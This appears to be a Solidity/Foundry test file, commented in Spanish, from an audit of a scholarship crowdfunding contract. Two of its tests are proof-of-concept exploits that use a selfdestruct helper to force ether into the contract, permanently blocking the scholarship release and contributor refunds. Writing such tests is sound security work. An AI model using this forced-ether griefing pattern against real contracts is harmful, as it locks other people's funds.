// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/08_ScholarshipFund.sol";

// Contrato que puede autodestruirse para forzar envío de ETH
contract ForceEther {
    constructor() payable {}

    function explode(address payable target) external {
        selfdestruct(target);
    }
}

contract Test08_ScholarshipFund is Test {
    ScholarshipFund public fund;
    address public organizer;
    address public contributor;
    address public student;

    uint256 public constant GOAL     = 5 ether;
    uint256 public constant DURATION = 7 days;

    function setUp() public {
        organizer   = makeAddr("organizer");
        contributor = makeAddr("contributor");
        student     = makeAddr("student");

        vm.prank(organizer);
        fund = new ScholarshipFund(GOAL, DURATION);

        // El contribuyente aporta exactamente el goal
        vm.deal(contributor, GOAL + 1 ether);
        vm.prank(contributor);
        fund.contribute{value: GOAL}();
    }

    /// @notice A-08-01: Un atacante envía 1 wei extra vía selfdestruct,
    ///         haciendo que balance > goal (no exactamente igual).
    ///         releaseScholarship() revierte siempre, bloqueando la beca.
    function test_exactBalance_griefing_blocksRelease() public {
        // Avanzamos al deadline
        vm.warp(block.timestamp + DURATION);

        // Verificamos que con balance == goal funciona (snapshot pre-ataque)
        assertEq(address(fund).balance, GOAL);

        // El atacante envía 1 wei extra para romper la igualdad estricta
        ForceEther bomb = new ForceEther{value: 1 wei}();
        bomb.explode(payable(address(fund)));

        assertEq(address(fund).balance, GOAL + 1 wei, "Balance ahora supera el goal");

        // Ahora releaseScholarship SIEMPRE revierte
        vm.prank(organizer);
        vm.expectRevert("Goal not reached");
        fund.releaseScholarship(payable(student));

        emit log_string("La beca queda bloqueada permanentemente por 1 wei extra");
    }

    /// @notice Flujo normal sin griefing: balance == goal → release exitoso
    function test_release_succeedsWhenBalanceEqualsGoal() public {
        vm.warp(block.timestamp + DURATION);

        assertEq(address(fund).balance, GOAL);

        uint256 studentBefore = student.balance;
        vm.prank(organizer);
        fund.releaseScholarship(payable(student));

        assertEq(student.balance - studentBefore, GOAL, "Estudiante recibio la beca");
        assertTrue(fund.released());
    }

    /// @notice M-08-01: Si el balance < goal (fracaso), los aportantes pueden reclamar reembolso.
    ///         Pero si alguien fuerza ETH extra, el balance puede quedar >= goal
    ///         y los contribuyentes tampoco podrán reclamar (claimRefund falla).
    function test_claimRefund_blockedByForcedEther() public {
        // Crear un fondo que NO alcanza el goal
        vm.prank(organizer);
        ScholarshipFund partialFund = new ScholarshipFund(GOAL, DURATION);

        vm.prank(contributor);
        partialFund.contribute{value: 1 ether}(); // Solo 1 de 5 ether

        // Un atacante fuerza ETH hasta >= goal
        vm.deal(address(this), GOAL);
        ForceEther bomb2 = new ForceEther{value: GOAL}();
        bomb2.explode(payable(address(partialFund)));

        vm.warp(block.timestamp + DURATION);

        // El contribuyente no puede reclamar reembolso (balance >= goal)
        vm.prank(contributor);
        vm.expectRevert("Refunds disabled");
        partialFund.claimRefund();

        emit log_string("Contribuyente atrapado: no puede reclamar reembolso por ETH forzado");
    }
}
